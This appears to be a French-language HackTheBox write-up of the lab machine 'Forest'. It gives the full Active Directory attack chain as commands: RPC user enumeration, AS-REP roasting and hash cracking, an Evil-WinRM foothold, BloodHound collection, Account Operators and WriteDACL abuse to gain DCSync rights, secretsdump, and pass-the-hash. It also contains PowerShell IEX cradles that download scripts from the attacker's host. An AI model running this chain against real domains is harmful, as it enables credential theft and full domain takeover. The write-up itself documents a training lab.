---
description: >-
  Forest HackTheBox Easy Windows machine writeup covering AXFR - Domain Zone Transfer Attack (Failed), RPC enumeration - Getting valid domain users, Performing an AS-RepRoast attack with the obtained users, and hash cracking, with practical commands, foothold analysis, and privilege escalation notes.
icon: windows
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Forest HackTheBox Writeup
{% embed url="https://app.hackthebox.com/machines/212" %}

{% hint style="warning" %}
**Skills:**

* AXFR - Domain Zone Transfer Attack (Failed)
* RPC Enumeration - Getting valid domain users
* Performing an AS-RepRoast attack with the obtained users
* Cracking Hashes
* Abusing WinRM - EvilWinRM
* Ldap Enumeration - ldapdomaindump
* BloodHound Enumeration
* Gathering system information with SharpHound.ps1 - PuckieStyle
* Representing and visualizing data in BloodHound
* Finding an attack vector in BloodHound
* Abusing Account Operators Group - Creating a new user
* Abusing Account Operators Group - Assigning a group to the newly created user
* Abusing WriteDacl in the domain - Granting DCSync Privileges
* DCSync Exploitation - Secretsdump.py
{% endhint %}

## Reconnaissance:

**Création de l'espace de travail :**

Nous établirons notre espace de travail en créant trois dossiers pour stocker les contenus importants, les exploits et les résultats de la reconnaissance à l'aide de Nmap.

<figure><img src="../../../.gitbook/assets/image (1559).png" alt=""><figcaption></figcaption></figure>

**Vérification de la Connectivité VPN**

Vérification de la connexion VPN pour assurer une communication stable avec la machine cible.

<figure><img src="../../../.gitbook/assets/image (1560).png" alt=""><figcaption></figcaption></figure>

**Recherche des ports ouverts avec Nmap :**

```bash
nmap -p- --open -sS --min-rate 5000 -vvv -n -Pn 10.10.10.161 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/image (1561).png" alt=""><figcaption></figcaption></figure>

**Analyse des ports ouverts avec extractport :**\
Utilisation de la fonction extractport pour afficher de manière synthétique les ports ouverts et les copier dans le presse-papiers.

<figure><img src="../../../.gitbook/assets/image (1562).png" alt=""><figcaption></figcaption></figure>

**Scan de la version des ports avec Nmap :**\
Utilisation de Nmap pour scanner la version des ports et extraction des informations dans le fichier "targeted" :

```bash
nmap -sCV -p88,135,139,389,445,464,593,636,3268,3269,5985,9389,47001,49664,49665,49666,49671,49676,49677,49682,49705,49914 10.10.10.161 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (1563).png" alt=""><figcaption></figcaption></figure>

## **Énumération et Exploitation:** <a href="#enumeration-et-exploitation" id="enumeration-et-exploitation"></a>

### **Reconnaissance SMB:** <a href="#reconnaissance-smb" id="reconnaissance-smb"></a>

Utilisation de CrackMapExec pour identifier le système d'exploitation

```bash
crackmapexec cmb 10.10.10.161
```

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/image (1564).png" alt=""><figcaption></figcaption></figure></div>

Pour résoudre les noms de domaine en adresses IP via DNS, on insère dans le fichier `/etc/hosts` le nom de domaine associé à son adresse IP<br>

<figure><img src="../../../.gitbook/assets/image (1566).png" alt=""><figcaption></figcaption></figure>

**Exploration des partages SMB sur le réseau pour identifier les ressources partagées mais aucun resultat.**

```bash
crackmapexec smb 10.10.10.161 --shares
```

```bash
smbclient -L 10.10.10.161 -N
```

<figure><img src="../../../.gitbook/assets/image (1565).png" alt=""><figcaption></figcaption></figure>

### **Reconnaissance RPC:** <a href="#reconnaissance-rpc" id="reconnaissance-rpc"></a>

Utilisation de rpcclient pour interagir avec les services RPC et collecter des informations sur les ressources

```bash
rpccclient -U "" 10.10.10.161 -N
enumdomusers
```

<figure><img src="../../../.gitbook/assets/image (1567).png" alt=""><figcaption></figcaption></figure>

#### Listons les groupes :

```bash
rpcclient -U "" 10.10.10.161 -N -c 'enumdomgroups'
```

<figure><img src="../../../.gitbook/assets/image (1569).png" alt=""><figcaption></figcaption></figure>

## ASREPRoast attack:

#### Disposant d'une liste d'utilisateurs valides, nous procéderons à une attaque AS-RepRoast, car nous n'avons pas besoin des mots de passe des utilisateurs.

Nous allons utiliser `grep` pour filtrer les noms des utilisateurs, puis insérer ces données dans un fichier

```bash
rpcclient -U "" 10.10.10.161 -N -c 'enumdomusers' | grep -oP '\[.*?\]' | grep -v 0x | tr -d '[]' > users
```

<figure><img src="../../../.gitbook/assets/image (1568).png" alt=""><figcaption></figcaption></figure>

#### Nous utilisons l'outil GetNPUsers.py pour extraire les informations sur les utilisateurs sans mot de passe :

```bash
GetNPUsers.py htb.local/ -no-pass -usersfile users
```

<figure><img src="../../../.gitbook/assets/image (1570).png" alt=""><figcaption></figcaption></figure>

#### Nous récupérons le hash du mot de passe de l'utilisateur "lucinda" et tentons de le casser avec John the Ripper en utilisant une liste de mots de passe prédéfinie :

```bash
john --wordlist=/usr/share/wordlists/rockyou.txt hash
```

<figure><img src="../../../.gitbook/assets/image (1571).png" alt=""><figcaption></figcaption></figure>

#### Nous utilisons CrackMapExec pour vérifier si le mot de passe craqué est correct en tentant une connexion WinRM :

```bash
crackmapexec winrm 10.10.10.161 -u 'svc-alfresco' -p 's3rvice'
```

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/image (1573).png" alt=""><figcaption></figcaption></figure></div>

#### Enfin, nous utilisons Evil-WinRM pour nous connecter à la machine distante avec les informations d'identification craquées :

```bash
evil-winrm -i 10.10.10.161 -u 'svc-alfresco' -p 's3rvice'
```

<figure><img src="../../../.gitbook/assets/image (1574).png" alt=""><figcaption></figcaption></figure>

## Privilege Escalation:

### Énumération du Domaine avec Bloodhound : <a href="#enumeration-du-domaine-avec-bloodhound" id="enumeration-du-domaine-avec-bloodhound"></a>

<details>

<summary>Installation Bloodhound:</summary>

```
apt install neo4j bloodhound
neo4j console &> /dev/null & disown
lsof -i:7474
```

**Connexion à Bloodhound avec les identifiants neo4j:neo4j.**

![](https://hacking-notes-jordan.gitbook.io/~gitbook/image?url=https:%2F%2F3892280740-files.gitbook.io%2F%7E%2Ffiles%2Fv0%2Fb%2Fgitbook-x-prod.appspot.com%2Fo%2Fspaces%252FOeqybfPyWliD6m1hbKa3%252Fuploads%252F5FZcDczkNZW0GsV9GveF%252Fimage.png%3Falt=media%26token=5de0c395-08b3-4abc-b373-683dddae7528\&width=300\&dpr=4\&quality=100\&sign=24bf837c04919e72ec25399b5eb63e0e4c1ea9abe1362606119b2c5ac4d8fd74)

**Lancement de Bloodhound.**

```bash
bloodhound &> /dev/null & disown
```

</details>

<figure><img src="../../../.gitbook/assets/image (1577).png" alt=""><figcaption></figcaption></figure>

### Collecte d'informations avec SharpHound.ps1 : <a href="#collecte-dinformations-avec-sharphound.ps1" id="collecte-dinformations-avec-sharphound.ps1"></a>

{% embed url="https://github.com/puckiestyle/powershell/blob/master/SharpHound.ps1" %}

### Transfert des données collectées vers un serveur Linux.

```bash
python3 -m http.server 80
```

```bash
IEX(New-object Net.WebClient).downloadString('http://10.10.14.8/SharpHound.ps1')
```

<figure><img src="../../../.gitbook/assets/image (2121).png" alt=""><figcaption></figcaption></figure>

```bash
Invoke-BloodHound -CollectionMethod All
```

<figure><img src="../../../.gitbook/assets/image (2122).png" alt=""><figcaption></figcaption></figure>

#### Nous transférons le fichier zip à notre équipe.

```bash
download C:\Users\svc-alfresco\Desktop\bh\20240329121547_BloodHound.zip data.zip
```

<figure><img src="../../../.gitbook/assets/image (2123).png" alt=""><figcaption></figcaption></figure>

**Importation du fichier zip dans Bloodhound.**

<figure><img src="../../../.gitbook/assets/image (1555).png" alt=""><figcaption></figcaption></figure>

### Analyse et Exploitation BloodHound : <a href="#analyse-et-exploitation" id="analyse-et-exploitation"></a>

#### Filtrage des données pour trouver le chemin le plus court vers l'administrateur de domaine.

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/image (1556).png" alt=""><figcaption></figcaption></figure></div>

#### Identification de l'appartenance à un groupe potentiellement problématique (Account Operator).

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/image (1557).png" alt=""><figcaption></figcaption></figure></div>

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/image (1558).png" alt=""><figcaption></figcaption></figure></div>

#### Utilisation de la capacité de création d'utilisateurs pour préparer une attaque DCSync.

```bash
net user jordanmacia password123$ /add /domain
```

<figure><img src="../../../.gitbook/assets/image (2125).png" alt=""><figcaption></figcaption></figure>

### Tentative de DCSync sans droits suffisants.

```bash
impacket-secretsdump htb.local/jordanmacia@10.10.10.161
```

<figure><img src="../../../.gitbook/assets/image (2127).png" alt=""><figcaption></figcaption></figure>

#### Ajout de l'utilisateur à un groupe avec des permissions plus élevées (`Exchange Windows Permissions`).

<figure><img src="../../../.gitbook/assets/image (2128).png" alt=""><figcaption></figcaption></figure>

```bash
net group "Exchange Windows Permissions" jordanmacia /add
```

<figure><img src="../../../.gitbook/assets/image (2130).png" alt=""><figcaption></figcaption></figure>

### Attaque WriteDACL:

<figure><img src="../../../.gitbook/assets/image (2131).png" alt=""><figcaption></figcaption></figure>

```bash
$SecPassword = ConvertTo-SecureString 'password123$' -AsPlainText -Force
$Cred = New-Object System.Management.Automation.PSCredential('htb.local\jordanmacia', $SecPassword)
```

Préparation de l'attaque WriteDACL en utilisant PowerView.ps1 pour ajouter une fonctionnalité.

{% embed url="https://github.com/PowerShellMafia/PowerSploit/blob/dev/Recon/PowerView.ps1" %}

<figure><img src="../../../.gitbook/assets/image (2132).png" alt=""><figcaption></figcaption></figure>

#### Transférer le fichier

```
python3 -m http.server 80
```

```bash
powershell "IEX(New-Object Net.WebClient).downloadString('http://10.10.14.11/PowerView.ps1')"
```

## Vulnerability DCSync Attack: <a href="#vulnerabilite-dcsync-attack" id="vulnerabilite-dcsync-attack"></a>

#### Exécution de la commande Add-DomainObjectAcl pour obtenir les hashs.

```
Add-DomainObjectAcl -Credential $Cred -TargetIdentity "DC=htb,DC=local" -PrincipalIdentity jordanmacia -Rights DCSync
```

#### Utilisation d'Impacket pour extraire les hashs avec l'utilisateur jordanmacia.

```
impacket-secretsdump htb.local/jordanmacia@10.10.10.161
```

<figure><img src="../../../.gitbook/assets/image (2133).png" alt=""><figcaption></figcaption></figure>

### Pass-the-Hash Attack:

Utilisation du hash NT de l'administrateur pour une attaque Pass-the-Hash.

```bash
evil-winrm -i 10.10.10.161 -u 'Administrator' -H '32693b11e6aa90eb43d32c72a07ceea6'
```

#### Accès au système avec les droits de l'administrateur.

<figure><img src="../../../.gitbook/assets/image (2134).png" alt=""><figcaption></figcaption></figure>

### Flag finale :)

<figure><img src="../../../.gitbook/assets/image (2135).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (1413).png" alt="" width="563"><figcaption></figcaption></figure>
